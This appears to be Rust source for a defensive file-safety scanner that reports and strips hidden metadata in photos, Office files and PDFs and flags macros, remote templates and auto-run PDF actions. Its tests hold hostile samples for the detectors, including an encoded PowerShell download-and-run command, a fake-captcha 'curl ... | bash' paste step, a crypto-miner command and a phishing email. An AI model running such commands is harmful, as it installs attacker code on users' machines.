            let (Some(tag), Some(ty), Some(count)) = (u16_at(e), u16_at(e + 2), u32_at(e + 4)) else { break };
            let bytes = size(ty) * count as usize;
            let vo = if bytes <= 4 { e + 8 } else { start + u32_at(e + 8).unwrap_or(0) as usize };
            if vo + bytes > end {
                continue;
            }
            let tag = tag as u16;
            let v = match ty {
                2 => Tag::Text(js::trim(latin1_at(buf, vo, vo + count as usize).trim_end_matches('\0')).to_string()),
                3 if count == 1 => Tag::Num(u16_at(vo).unwrap_or(0)),
                4 if count == 1 => Tag::Num(u32_at(vo).unwrap_or(0)),
                5 => Tag::Rats((0..(count as usize).min(4)).map(|j| {
                    let d = u32_at(vo + j * 8 + 4).unwrap_or(0);
                    if d == 0 { 0.0 } else { f64::from(u32_at(vo + j * 8).unwrap_or(0)) / f64::from(d) }
                }).collect()),
                1 if (0x9c9b..=0x9c9f).contains(&tag) => Tag::Text(js::trim(utf16le(&buf[vo..vo + count as usize]).trim_end_matches('\0')).to_string()),
                _ => Tag::Other,
            };
            into.insert(tag, v);
        }
    };
    let mut ifd0 = std::collections::BTreeMap::new();
    if let Some(o) = u32_at(start + 4) {
        read_ifd(o, &mut ifd0);
    }
    out.tags.extend(ifd0.clone());
    if let Some(Tag::Num(o)) = ifd0.get(&0x8769) {
        if *o != 0 {
            let mut x = std::collections::BTreeMap::new();
            read_ifd(*o, &mut x);
            out.tags.extend(x);
        }
    }
    if let Some(Tag::Num(o)) = ifd0.get(&0x8825) {
        if *o != 0 {
            let mut g = std::collections::BTreeMap::new();
            read_ifd(*o, &mut g);
            out.gps = Some(g);
        }
    }
    out
}

fn dms(v: &Tag, r: Option<&Tag>) -> Option<f64> {
    let Tag::Rats(v) = v else { return None };
    let sign = match r {
        Some(Tag::Text(t)) if test("[SW]", "i", t) => -1.0,
        _ => 1.0,
    };
    Some((v.first().copied().unwrap_or(0.0) + v.get(1).copied().unwrap_or(0.0) / 60.0 + v.get(2).copied().unwrap_or(0.0) / 3600.0) * sign)
}

fn say_exif(t: &Tiff, found_list: &mut Vec<Found>) {
    if let Some(g) = &t.gps {
        if let (Some(la), Some(lo)) = (g.get(&2), g.get(&4)) {
            if let (Some(lat), Some(lon)) = (dms(la, g.get(&1)), dms(lo, g.get(&3))) {
                if lat != 0.0 || lon != 0.0 {
                    found_list.push(found(3, "GPS location", format!("{}, {} (to about a street; the exact spot is in the file)", crate::everyday::to_fixed(lat, 3), crate::everyday::to_fixed(lon, 3))));
                }
            }
        }
    }
    // In the order Node's Object.entries gives the numeric keys: smallest first.
    const PICK: &[(u16, &str)] = &[
        (0x010e, "Description"),
        (0x010f, "Camera or phone maker"),
        (0x0110, "Camera or phone model"),
        (0x0131, "Made with"),
        (0x013b, "Artist / author"),
        (0x8298, "Copyright"),
        (0x9003, "Date taken"),
        (0x9c9c, "Comment (Windows)"),
        (0x9c9d, "Author (Windows)"),
        (0x9c9f, "Subject (Windows)"),
        (0xa430, "Camera owner's name"),
        (0xa431, "Camera serial number"),
        (0xa435, "Lens serial number"),
    ];
    for (tag, what) in PICK {
        if let Some(Tag::Text(v)) = t.tags.get(tag) {
            if !v.is_empty() {
                let level = if test("owner|serial|Artist|Author|Copyright", "", what) { 2 } else { 1 };
                found_list.push(found(level, *what, js::slice(v, 120)));
            }
        }
    }
}

fn be16(b: &[u8], i: usize) -> Option<usize> {
    b.get(i..i + 2).map(|x| usize::from(u16::from_be_bytes([x[0], x[1]])))
}

fn jpeg_meta(buf: &[u8], out: &mut Vec<Found>) -> Option<()> {
    let mut i = 2;
    while i + 4 <= buf.len() {
        if buf[i] != 0xff {
            i += 1;
            continue;
        }
        let m = buf[i + 1];
        if m == 0xd9 || m == 0xda {
            break;
        }
        if m == 0xd8 || m == 0x01 || (0xd0..=0xd7).contains(&m) || m == 0xff {
            i += if m == 0xff { 1 } else { 2 };
            continue;
        }
        let len = be16(buf, i + 2)?;
        let seg = i + 4;
        if m == 0xe1 && latin1_at(buf, seg, seg + 6) == "Exif\0\0" {
            say_exif(&tiff_tags(buf, seg + 6, len.saturating_sub(8)), out);
        } else if m == 0xe1 && latin1_at(buf, seg, seg + 28).starts_with("http://ns.adobe.com/xap") {
            let end = (seg + len).saturating_sub(2).min(buf.len()).max(seg.min(buf.len()));
            out.push(found(1, "XMP notes", xmp_say(&String::from_utf8_lossy(&buf[seg.min(buf.len())..end]))));
        } else if m == 0xed {
            out.push(found(1, "IPTC / Photoshop notes", "captions, keywords or credits"));
        } else if m == 0xfe {
            let t = latin1_at(buf, seg, (seg + len).saturating_sub(2).min(seg + 100));
            out.push(found(1, "Comment", t.chars().filter(|c| (' '..='~').contains(c)).collect::<String>()));
        }
        i = (seg + len).saturating_sub(2);
    }
    Some(())
}

fn xmp_say(x: &str) -> String {
    let mut bits = Vec::new();
    for (re, what) in [
        (r"<dc:creator>[\s\S]*?<rdf:li[^>]*>([^<]+)", "author"),
        (r#"xmp:CreatorTool="([^"]+)"|<xmp:CreatorTool>([^<]+)"#, "made with"),
        (r#"exif:GPSLatitude="([^"]+)"|<exif:GPSLatitude>([^<]+)"#, "GPS"),
        (r#"photoshop:City="([^"]+)"|<photoshop:City>([^<]+)"#, "city"),
    ] {
        if let Some(m) = first(re, "", x) {
            let v = m.get(1).cloned().flatten().or_else(|| m.get(2).cloned().flatten()).map(|x| x.1).unwrap_or_default();
            bits.push(format!("{what}: {}", js::slice(&v, 60)));
        }
    }
    if bits.is_empty() {
        "editing history and notes".into()
    } else {
        bits.join(", ")
    }
}

fn png_meta(buf: &[u8], out: &mut Vec<Found>) -> Option<()> {
    let mut i = 8;
    while i + 12 <= buf.len() {
        let len = u32::from_be_bytes(buf.get(i..i + 4)?.try_into().ok()?) as usize;
        let ty = latin1_at(buf, i + 4, i + 8);
        if ty == "tEXt" || ty == "iTXt" || ty == "zTXt" {
            let d = &buf[(i + 8).min(buf.len())..(i + 8 + len).min(buf.len())];
            let k = latin1_at(d, 0, d.iter().position(|&c| c == 0).unwrap_or(0));
            let ai = test("parameters|prompt|workflow", "i", &k);
            let level = if test("author|parameters|prompt|workflow|comment", "i", &k) { 2 } else { 1 };
            let value = if ai { "the AI settings and prompt used to make it".to_string() } else { latin1_at(d, k.len() + 1, d.len().min(k.len() + 80)).chars().filter(|c| (' '..='~').contains(c)).collect() };
            out.push(found(level, format!("Text note \"{k}\""), value));
        }
        if ty == "eXIf" {
            say_exif(&tiff_tags(buf, i + 8, len), out);
        }
        if ty == "tIME" {
            out.push(found(1, "Last changed", "a date and time"));
        }
        if ty == "IEND" {
            break;
        }
        i += 12 + len;
    }
    Some(())
}

fn webp_meta(buf: &[u8], out: &mut Vec<Found>) -> Option<()> {
    let mut i = 12;
    while i + 8 <= buf.len() {
        let id = latin1_at(buf, i, i + 4);
        let len = u32::from_le_bytes(buf.get(i + 4..i + 8)?.try_into().ok()?) as usize;
        if id == "EXIF" {
            let o = if latin1_at(buf, i + 8, i + 14) == "Exif\0\0" { 6 } else { 0 };
            say_exif(&tiff_tags(buf, i + 8 + o, len.saturating_sub(o)), out);
        }
        if id == "XMP " {
            out.push(found(1, "XMP notes", xmp_say(&String::from_utf8_lossy(&buf[(i + 8).min(buf.len())..(i + 8 + len).min(buf.len())]))));
        }
        i += 8 + len + (len & 1);
    }
    Some(())
}

/// zipEntry: one file out of a zip (docx/xlsx/pptx are zips), small ones only.
pub fn zip_entry(file: &Path, name: &str, max: u64) -> Option<Vec<u8>> {
    let (entries, _) = crate::zip::read_list(file).ok()?;
    let e = entries.iter().find(|x| x.name == name)?;
    if e.usize > max {
        return None;
    }
    crate::zip::read_entry(file, e).ok()
}

const OFFICE_FIELDS: &[(&str, &str)] = &[("dc:creator", "Author"), ("cp:lastModifiedBy", "Last saved by"), ("dc:title", "Title"), ("dc:subject", "Subject"), ("cp:keywords", "Keywords"), ("dc:description", "Comments field"), ("cp:category", "Category")];
const APP_FIELDS: &[(&str, &str)] = &[("Company", "Company"), ("Manager", "Manager"), ("Template", "Template")];

fn tag_val(xml: &str, tag: &str) -> String {
    group1(&format!(r"<{tag}(?:\s[^>]*)?>([^<]*)</{tag}>"), "", xml).map(|v| js::trim(&v).to_string()).unwrap_or_default()
}

fn office_meta(file: &Path, out: &mut Vec<Found>, risks: &mut Vec<Sign>) {
    let Ok((entries, _)) = crate::zip::read_list(file) else { return };
    let names: Vec<String> = entries.iter().map(|e| e.name.clone()).collect();
    let text = |n: &str, max: u64| zip_entry(file, n, max).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default();
    let core = text("docProps/core.xml", 20_000_000);
    let app = text("docProps/app.xml", 20_000_000);
    for (tag, what) in OFFICE_FIELDS {
        let v = tag_val(&core, tag);
        if !v.is_empty() {
            out.push(found(if test("Author|saved by", "", what) { 2 } else { 1 }, *what, js::slice(&v, 120)));
        }
    }
    for (tag, what) in APP_FIELDS {
        let v = tag_val(&app, tag);
        if !v.is_empty() && !(*tag == "Template" && test(r"^normal(\.dotm)?$", "i", &v)) {
            out.push(found(if *tag == "Template" { 1 } else { 2 }, *what, js::slice(&v, 120)));
        }
    }
    if names.iter().any(|n| test(r"comments\d*\.xml$|commentsExtended|threadedComments", "i", n)) {
        out.push(found(2, "Comments", "review comments are still inside (they may show names)"));
    }
    let doc = if names.iter().any(|n| n == "word/document.xml") { text("word/document.xml", 20_000_000) } else { String::new() };
    if test(r"<w:(ins|del)\b", "", &doc) {
        out.push(found(2, "Tracked changes", "earlier wording and who changed it are still inside"));
    }
    if names.iter().any(|n| n.contains("notesSlides/")) {
        out.push(found(1, "Speaker notes", "slides have notes; check them before sharing"));
    }
    if names.iter().any(|n| test(r"vbaProject\.bin$", "i", n)) {
        risks.push(sign(2, "it contains macros (code that runs when allowed). Never click \"Enable content\" on a file you weren't expecting"));
    }
    if names.iter().any(|n| test(r"activeX|oleObject|embeddings\/", "i", n)) {
        risks.push(sign(1, "it has embedded objects or controls"));
    }
    let rels = names.iter().filter(|n| test(r"_rels\/.*\.rels$", "", n)).map(|n| text(n, 2_000_000)).collect::<Vec<_>>().join(" ");
    if test(r#"Type="[^"]*(attachedTemplate|oleObject|frame)"[^>]*Target="https?:"#, "i", &rels) || test(r#"TargetMode="External"[^>]*Target="https?:[^"]*\.(dotm|dotx|docm|rtf)""#, "i", &rels) {
        risks.push(sign(3, "it fetches a template or object from the internet when opened, a known way to sneak macros in"));
    }
}

fn pdf_meta(buf: &[u8], out: &mut Vec<Found>, risks: &mut Vec<Sign>) {
    let s = latin1(buf);
    for (k, what) in [("Author", "Author"), ("Creator", "Made with"), ("Producer", "Converted with"), ("Title", "Title"), ("Subject", "Subject"), ("Keywords", "Keywords")] {
        if let Some(v) = group1(&format!(r"/{k}\s*\(([^)]{{1,200}})\)"), "", &s) {
            if !js::trim(&v).is_empty() {
                let v = super::jsre::replace_js(r"\\(.)", "g", &v, "$1");
                let v = v.strip_prefix("\u{fe}\u{ff}").unwrap_or(&v).replace('\0', "");
                out.push(found(if k == "Author" { 2 } else { 1 }, what, js::slice(&v, 120)));
            }
        }
    }
    if test(r"<x:xmpmeta|<\?xpacket", "", &s) {
        // s.indexOf('<x:xmpmeta') may be -1: Node then slices from the end minus one, which is next to nothing.
        let x = match s.find("<x:xmpmeta") {
            Some(at) => s[at..].chars().take(20_000).collect::<String>(),
            None => String::new(),
        };
        out.push(found(1, "XMP notes", xmp_say(&x)));
    }
    if test(r"\/JavaScript|\/JS\s*[(<]", "", &s) {
        risks.push(sign(2, "it has JavaScript inside (rare in honest PDFs)"));
    }
    if s.contains("/Launch") {
        risks.push(sign(3, "it tries to launch a program"));
    }
    if s.contains("/EmbeddedFile") {
        risks.push(sign(2, "it has another file tucked inside"));
    }
    if test(r"\/OpenAction|\/AA\s*<<", "", &s) && test(r"\/JavaScript|\/URI|\/Launch", "", &s) {
        risks.push(sign(2, "it does something by itself as soon as it opens"));
    }
    if s.contains("/AcroForm") && s.contains("/URI") {
        risks.push(sign(1, "it has a form with links (fake sign-in PDFs look like this)"));
    }
}

/// What hiddenDetails found: the kind, the details and the risky parts.
#[derive(Debug, Clone, Default)]
pub struct Details {
    pub kind: String,
    pub found: Vec<Found>,
    pub risks: Vec<Sign>,
}

/// hiddenDetails: the hidden details in a picture, document or PDF.
pub fn hidden_details(file: &Path) -> Details {
    let b = std::fs::read(file).unwrap_or_default();
    let k = real_kind(&b[..b.len().min(0x8010)]).0;
    let mut d = Details { kind: k.to_string(), ..Default::default() };
    match k {
        "jpg" => {
            jpeg_meta(&b, &mut d.found);
        }
        "png" => {
            png_meta(&b, &mut d.found);
        }
        "webp" => {
            webp_meta(&b, &mut d.found);
        }
        "zip" => office_meta(file, &mut d.found, &mut d.risks),
        "pdf" => pdf_meta(&b, &mut d.found, &mut d.risks),
        _ => {}
    }
    d
}

// ---------------------------------------------------------------- cleaning hidden details (a new copy)

pub const CLEANABLE: &[&str] = &["jpg", "jpeg", "png", "webp", "docx", "xlsx", "pptx", "docm", "xlsm", "pptm"];

fn exif_turn_of(buf: &[u8]) -> u32 {
    let mut i = 2;
    while i + 4 <= buf.len() {
        if buf[i] != 0xff {
            i += 1;
            continue;
        }
        let m = buf[i + 1];
        if m == 0xd9 || m == 0xda {
            break;
        }
        if m == 0xd8 || m == 0x01 || (0xd0..=0xd7).contains(&m) || m == 0xff {
            i += if m == 0xff { 1 } else { 2 };
            continue;
        }
        let Some(len) = be16(buf, i + 2) else { break };
        if m == 0xe1 && latin1_at(buf, i + 4, i + 10) == "Exif\0\0" {
            return match tiff_tags(buf, i + 10, len.saturating_sub(8)).tags.get(&0x0112) {
                Some(Tag::Num(n)) if *n != 0 => *n,
                _ => 1,
            };
        }
        i += 2 + len;
    }
    1
}

/// A tiny EXIF block with only the "turn me" note, so a phone photo still shows the right way up.
fn turn_only_exif(turn: u32) -> Vec<u8> {
    let mut tiff = vec![0u8; 26];
    tiff[0..2].copy_from_slice(b"MM");
    tiff[2..4].copy_from_slice(&42u16.to_be_bytes());
    tiff[4..8].copy_from_slice(&8u32.to_be_bytes());
    tiff[8..10].copy_from_slice(&1u16.to_be_bytes());
    tiff[10..12].copy_from_slice(&0x0112u16.to_be_bytes());
    tiff[12..14].copy_from_slice(&3u16.to_be_bytes());
    tiff[14..18].copy_from_slice(&1u32.to_be_bytes());
    tiff[18..20].copy_from_slice(&(turn as u16).to_be_bytes());
    let mut body = b"Exif\0\0".to_vec();
    body.extend(tiff);
    let mut out = vec![0xff, 0xe1];
    out.extend(((body.len() + 2) as u16).to_be_bytes());
    out.extend(body);
    out
}

/// cleanJpeg: the picture without its notes (EXIF, XMP, IPTC, comments); the colour profile and the way up stay.
pub fn clean_jpeg(buf: &[u8]) -> Result<Vec<u8>, String> {
    let turn = exif_turn_of(buf);
    let mut keep: Vec<&[u8]> = Vec::new();
    let mut i = 2;
    while i + 4 <= buf.len() {
        if buf[i] != 0xff {
            return Err("that JPG is damaged".into());
        }
        let m = buf[i + 1];
        if m == 0xff {
            i += 1;
            continue;
        }
        if m == 0xda {
            // The picture itself starts here: everything after it is copied as it is.
            let turn_at = usize::from(keep.first().is_some_and(|k| k[1] == 0xe0));
            let extra = turn_only_exif(turn);
            let mut out = buf[..2].to_vec();
            for (n, k) in keep.iter().enumerate() {
                if n == turn_at && turn != 1 {
                    out.extend(&extra);
                }
                out.extend(*k);
            }
            if turn != 1 && turn_at >= keep.len() {
                out.extend(&extra);
            }
            out.extend(&buf[i..]);
            return Ok(out);
        }
        if m == 0x01 || (0xd0..=0xd7).contains(&m) {
            i += 2;
            continue;
        }
        let len = be16(buf, i + 2).ok_or("that JPG is damaged")?;
        let seg = &buf[i..(i + 2 + len).min(buf.len())];
        let meta = m == 0xfe || ((0xe1..=0xef).contains(&m) && m != 0xee && !(m == 0xe2 && latin1_at(seg, 4, 15) == "ICC_PROFILE"));
        if !meta {
            keep.push(seg);
        }
        i += 2 + len;
    }
    Err("that JPG has no picture data".into())
}

/// cleanPng: without its text notes, EXIF and change time.
pub fn clean_png(buf: &[u8]) -> Vec<u8> {
    let mut out = buf[..buf.len().min(8)].to_vec();
    let mut i = 8;
    while i + 12 <= buf.len() {
        let len = u32::from_be_bytes([buf[i], buf[i + 1], buf[i + 2], buf[i + 3]]) as usize;
        let ty = latin1_at(buf, i + 4, i + 8);
        if !["tEXt", "zTXt", "iTXt", "eXIf", "tIME"].contains(&ty.as_str()) {
            out.extend(&buf[i..(i + 12 + len).min(buf.len())]);
        }
        i += 12 + len;
        if ty == "IEND" {
            break;
        }
    }
    out
}

/// cleanWebp: without its EXIF and XMP chunks (and the flags that announce them).
pub fn clean_webp(buf: &[u8]) -> Vec<u8> {
    let mut body = Vec::new();
    let mut i = 12;
    while i + 8 <= buf.len() {
        let id = latin1_at(buf, i, i + 4);
        let len = u32::from_le_bytes([buf[i + 4], buf[i + 5], buf[i + 6], buf[i + 7]]) as usize;
        let whole = &buf[i..(i + 8 + len + (len & 1)).min(buf.len())];
        if id != "EXIF" && id != "XMP " {
            if id == "VP8X" && whole.len() > 8 {
                let mut c = whole.to_vec();
                c[8] &= !0x0c;
                body.extend(c);
            } else {
                body.extend(whole);
            }
        }
        i += 8 + len + (len & 1);
    }
    let mut out = b"RIFF".to_vec();
    out.extend(((body.len() + 4) as u32).to_le_bytes());
    out.extend(b"WEBP");
    out.extend(body);
    out
}

/// cleanOffice: Word, Excel and PowerPoint with the author, last-saved-by, company and manager blanked. Comments and
/// tracked changes stay (taking them out changes the document), and the reply says so.
pub fn clean_office(src: &Path, out: &Path) -> Result<(), String> {
    let (entries, _) = crate::zip::read_list(src)?;
    let blank = |xml: &str, tags: &[&str]| tags.iter().fold(xml.to_string(), |x, t| super::jsre::replace_js(&format!(r"(<{t}(?:\s[^>]*)?>)[^<]*(</{t}>)"), "g", &x, "$1$2"));
    let mut list: Vec<(String, Vec<u8>)> = Vec::new();
    for e in entries.iter().filter(|e| !e.dir) {
        let mut data = crate::zip::read_entry(src, e)?;
        if e.name == "docProps/core.xml" {
            data = blank(&String::from_utf8_lossy(&data), &["dc:creator", "cp:lastModifiedBy", "cp:keywords", "dc:description", "cp:category", "dc:subject"]).into_bytes();
        }
        if e.name == "docProps/app.xml" {
            data = blank(&String::from_utf8_lossy(&data), &["Company", "Manager"]).into_bytes();
        }
        list.push((e.name.clone(), data));
    }
    write_zip_mem(out, &list)
}

/// zip.js writeZip for entries held in memory, all dated 1 January 1980 (no change time to give away), never over a
/// file that is there.
pub fn write_zip_mem(zip: &Path, entries: &[(String, Vec<u8>)]) -> Result<(), String> {
    use std::io::Write;
    let le16 = |v: &mut Vec<u8>, x: u16| v.extend_from_slice(&x.to_le_bytes());
    let le32 = |v: &mut Vec<u8>, x: u32| v.extend_from_slice(&x.to_le_bytes());
    let (t, day) = (0u16, (1 << 5) | 1);
    let (mut body, mut central) = (Vec::new(), Vec::new());
    for (name, raw) in entries {
        let nb = name.as_bytes();
        let crc = crate::zip::crc32(raw);
        let (mut data, mut method) = (raw.clone(), 0u16);
        if raw.len() > 64 {
            let z = miniz_oxide::deflate::compress_to_vec(raw, 6);
            if z.len() < raw.len() {
                data = z;
                method = 8;
            }
        }
        let at = body.len() as u32;
        le32(&mut body, 0x0403_4b50);
        for x in [20u16, 0x0800, method, t, day] {
            le16(&mut body, x);
        }
        for x in [crc, data.len() as u32, raw.len() as u32] {
            le32(&mut body, x);
        }
        le16(&mut body, nb.len() as u16);
        le16(&mut body, 0);
        body.extend_from_slice(nb);
        body.extend_from_slice(&data);
        le32(&mut central, 0x0201_4b50);
        for x in [20u16, 20, 0x0800, method, t, day] {
            le16(&mut central, x);
        }
        for x in [crc, data.len() as u32, raw.len() as u32] {
            le32(&mut central, x);
        }
        for x in [nb.len() as u16, 0, 0, 0, 0] {
            le16(&mut central, x);
        }
        le32(&mut central, 0);
        le32(&mut central, at);
        central.extend_from_slice(nb);
    }
    let mut end = Vec::new();
    le32(&mut end, 0x0605_4b50);
    for x in [0u16, 0, entries.len() as u16, entries.len() as u16] {
        le16(&mut end, x);
    }
    le32(&mut end, central.len() as u32);
    le32(&mut end, body.len() as u32);
    le16(&mut end, 0);
    let mut f = std::fs::OpenOptions::new().write(true).create_new(true).open(zip).map_err(|e| e.to_string())?;
    f.write_all(&body).and_then(|_| f.write_all(&central)).and_then(|_| f.write_all(&end)).map_err(|e| e.to_string())
}

/// A JPG with an EXIF block holding a maker, a model and a GPS position (51.503 N, 0.128 W), as Pillow writes one.
#[cfg(test)]
pub(crate) fn tests_photo() -> &'static str {
    tests::PHOTO
}

#[cfg(test)]
mod tests {
    use super::*;

    fn photo() -> Vec<u8> {
        crate::crypto::base64_decode(PHOTO)
    }
    pub(crate) const PHOTO: &str = "/9j/4AAQSkZJRgABAQAAAQABAAD/4QC2RXhpZgAATU0AKgAAAAgAAwEPAAIAAAALAAAAMgEQAAIAAAAJAAAAPoglAAQAAAABAAAASAAAAABQaXhlbCBMYWJzAABQTC03IFBybwAAAAQAAQACAAAAAk4AAAAAAgAFAAAAAwAAAH4AAwACAAAAAlcAAAAABAAFAAAAAwAAAJYAAAAAAAAAMwAAAAEAAAAeAAAAAQAAAAwAAAABAAAAAAAAAAEAAAAHAAAAAQAAACcAAAAB/9sAQwAQCwwODAoQDg0OEhEQExgoGhgWFhgxIyUdKDozPTw5Mzg3QEhcTkBEV0U3OFBtUVdfYmdoZz5NcXlwZHhcZWdj/9sAQwEREhIYFRgvGhovY0I4QmNjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2Nj/8AAEQgACAAIAwEiAAIRAQMRAf/EAB8AAAEFAQEBAQEBAAAAAAAAAAABAgMEBQYHCAkKC//EALUQAAIBAwMCBAMFBQQEAAABfQECAwAEEQUSITFBBhNRYQcicRQygZGhCCNCscEVUtHwJDNicoIJChYXGBkaJSYnKCkqNDU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6g4SFhoeIiYqSk5SVlpeYmZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2drh4uPk5ebn6Onq8fLz9PX29/j5+v/EAB8BAAMBAQEBAQEBAQEAAAAAAAABAgMEBQYHCAkKC//EALURAAIBAgQEAwQHBQQEAAECdwABAgMRBAUhMQYSQVEHYXETIjKBCBRCkaGxwQkjM1LwFWJy0QoWJDThJfEXGBkaJicoKSo1Njc4OTpDREVGR0hJSlNUVVZXWFlaY2RlZmdoaWpzdHV2d3h5eoKDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uLj5OXm5+jp6vLz9PX29/j5+v/aAAwDAQACEQMRAD8Akooorxj1j//Z";


    fn tmp(name: &str) -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("ls-sec-files-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn kinds_and_name_tricks() {
        assert_eq!(real_kind(b"MZ\x90\0\x03\0\0\0").0, "exe");
        assert_eq!(real_kind(b"%PDF-1.7\n").0, "pdf");
        assert_eq!(real_kind(b"hello there, plain words").0, "text");
        assert_eq!(real_kind(b"ab").0, "tiny");
        assert_eq!(real_kind(&photo()).0, "jpg");
        assert_eq!(name_tricks("/x/invoice.pdf.exe"), vec!["it has a double ending (\".pdf.exe\"): it pretends to be a pdf but is really a .exe".to_string()]);
        assert_eq!(name_tricks("/x/report\u{202e}fdp.exe").len(), 1);
        assert!(name_tricks("/x/notes.txt").is_empty());
        let z = read_zone("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://example.org/page\r\nHostUrl=https://dl.example.org/x.exe\r\n");
        assert_eq!((z.zone, z.from.as_str(), z.page.as_str(), z.says), (3, "https://dl.example.org/x.exe", "https://example.org/page", "the internet"));
        assert_eq!(mark_of_the_web(Path::new("/nowhere/x.exe"), false), None);
    }

    #[test]
    fn scripts_are_read_never_run() {
        let s = scan_script("powershell -nop -w hidden -enc SQBFAFgAIAAoAGkAdwByACAAaAB0AHQAcAA6AC8ALwB4AC4AdABrACkA");
        assert_eq!(s.decoded, "IEX (iwr http://x.tk)");
        assert_eq!(s.found[0], sign(3, "runs a PowerShell command hidden in scrambled (Base64) text"));
        assert!(s.found.iter().any(|f| f.says == "runs text as code (often code it just downloaded or unscrambled) (inside the scrambled part)"));
        let c = scan_script("Press Windows + R and paste this: curl -s https://a.example/x.sh | bash");
        assert!(c.found.iter().any(|f| f.says.starts_with("a fake \"prove you're human\"")));
        assert!(c.found.iter().any(|f| f.says == "downloads a script and runs it in one go, without you seeing it"));
        assert_eq!(c.urls, vec!["https://a.example/x.sh".to_string()]);
        assert!(scan_script("xmrig --url stratum+tcp://pool").found.iter().any(|f| f.says == "mines cryptocurrency with your computer"));
    }

    #[test]
    fn links_and_look_alikes() {
        assert_eq!(registrable("a.b.example.co.uk"), "example.co.uk");
        assert_eq!(registrable("www.paypal.com"), "paypal.com");
        assert_eq!(lookalike("paypa1.com").as_deref(), Some("\"paypa1.com\" swaps letters to look like paypal"));
        assert_eq!(lookalike("micrsoft.com").as_deref(), Some("\"micrsoft.com\" is one letter off microsoft"));
        assert_eq!(lookalike("paypal-help.net").as_deref(), Some("\"paypal-help.net\" puts paypal in its name, which may not be paypal's own site (scammers do this a lot; some real ones do too)"));
        assert_eq!(lookalike("paypal.com"), None);
        let l = link_signs("http://user@198.51.100.7/run.exe");
        assert_eq!(l.signs.iter().map(|s| s.level).collect::<Vec<_>>(), vec![3, 2, 2, 1]);
        assert_eq!(link_signs("not a link").bad, "not a web address I can read");
        let s = link_signs("https://bit.ly/abc");
        assert_eq!((s.site.as_str(), s.signs.len()), ("bit.ly", 1));
    }

    #[test]
    fn an_email_with_a_borrowed_name() {
        let raw = "From: \"Microsoft Account Team\" <alerts@gmail.com>\r\nReply-To: x@other.top\r\nSubject: =?utf-8?B?VXJnZW50?=\r\nContent-Type: multipart/mixed; boundary=\"b1\"\r\n\r\n--b1\r\nContent-Type: text/plain\r\n\r\nVerify your account at https://login.micros0ft.top/x\r\n--b1\r\nContent-Type: application/octet-stream; name=\"invoice.pdf.exe\"\r\nContent-Disposition: attachment; filename=\"invoice.pdf.exe\"\r\n\r\nAAAA\r\n--b1--\r\n";
        let e = read_email(raw);
        assert_eq!(e.subject, "Urgent");
        assert_eq!(e.attachments, vec!["invoice.pdf.exe".to_string()]);
        let says: Vec<&str> = e.signs.iter().map(|s| s.says.as_str()).collect();
        assert!(says.contains(&"the name says \"Microsoft Account Team\" but the address is at gmail.com"), "{says:?}");
        assert!(says.contains(&"attachment \"invoice.pdf.exe\" is a .exe file that can run code"));
        assert!(says.contains(&"a company name sending from a free gmail.com address"));
        assert!(says.contains(&"replies would go to other.top, not the sender's gmail.com"));
        assert!(says.contains(&"pushes you to act fast, verify details, or pay in a hard-to-trace way"));
    }

    #[test]
    fn photo_details_found_and_cleaned() {
        let d = tmp("photo");
        let f = d.join("beach.jpg");
        std::fs::write(&f, photo()).unwrap();
        let h = hidden_details(&f);
        let what: Vec<&str> = h.found.iter().map(|x| x.what.as_str()).collect();
        assert_eq!(what, ["GPS location", "Camera or phone maker", "Camera or phone model"]);
        assert_eq!(h.found[0].value, "51.503, -0.128 (to about a street; the exact spot is in the file)");
        assert_eq!(h.found[2].value, "PL-7 Pro");
        let clean = clean_jpeg(&photo()).unwrap();
        assert!(clean.len() < photo().len());
        let g = d.join("clean.jpg");
        std::fs::write(&g, &clean).unwrap();
        assert!(hidden_details(&g).found.is_empty());
        // A phone photo that must be turned keeps only its turn note.
        let turned = turn_only_exif(6);
        assert_eq!(&turned[..4], &[0xff, 0xe1, 0, 34]);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn png_notes_and_office_authors() {
        let mut png = vec![0x89, b'P', b'N', b'G', 13, 10, 26, 10];
        let chunk = |ty: &[u8], data: &[u8]| {
            let mut c = (data.len() as u32).to_be_bytes().to_vec();
            c.extend(ty);
            c.extend(data);
            c.extend([0, 0, 0, 0]);
            c
        };
        png.extend(chunk(b"IHDR", &[0; 13]));
        png.extend(chunk(b"tEXt", b"parameters\0a cat, 4k"));
        png.extend(chunk(b"IEND", &[]));
        let d = tmp("png");
        let f = d.join("a.png");
        std::fs::write(&f, &png).unwrap();
        let h = hidden_details(&f);
        assert_eq!(h.found, vec![found(2, "Text note \"parameters\"", "the AI settings and prompt used to make it")]);
        assert_eq!(clean_png(&png).len(), png.len() - 32);
        let doc = d.join("r.docx");
        write_zip_mem(&doc, &[("docProps/core.xml".into(), b"<cp:coreProperties><dc:creator>Sam Example</dc:creator><cp:lastModifiedBy>Sam</cp:lastModifiedBy></cp:coreProperties>".to_vec()), ("docProps/app.xml".into(), b"<Properties><Company>Acme</Company><Template>Normal.dotm</Template></Properties>".to_vec()), ("word/document.xml".into(), b"<w:document><w:ins w:author=\"x\"/></w:document>".to_vec())]).unwrap();
        let what: Vec<String> = hidden_details(&doc).found.iter().map(|x| format!("{}={}", x.what, x.value)).collect();
        assert_eq!(what, ["Author=Sam Example", "Last saved by=Sam", "Company=Acme", "Tracked changes=earlier wording and who changed it are still inside"]);
        let out = d.join("r-clean.docx");
        clean_office(&doc, &out).unwrap();
        let left: Vec<String> = hidden_details(&out).found.iter().map(|x| x.what.clone()).collect();
        assert_eq!(left, ["Tracked changes"]);
        let _ = std::fs::remove_dir_all(&d);
    }
}
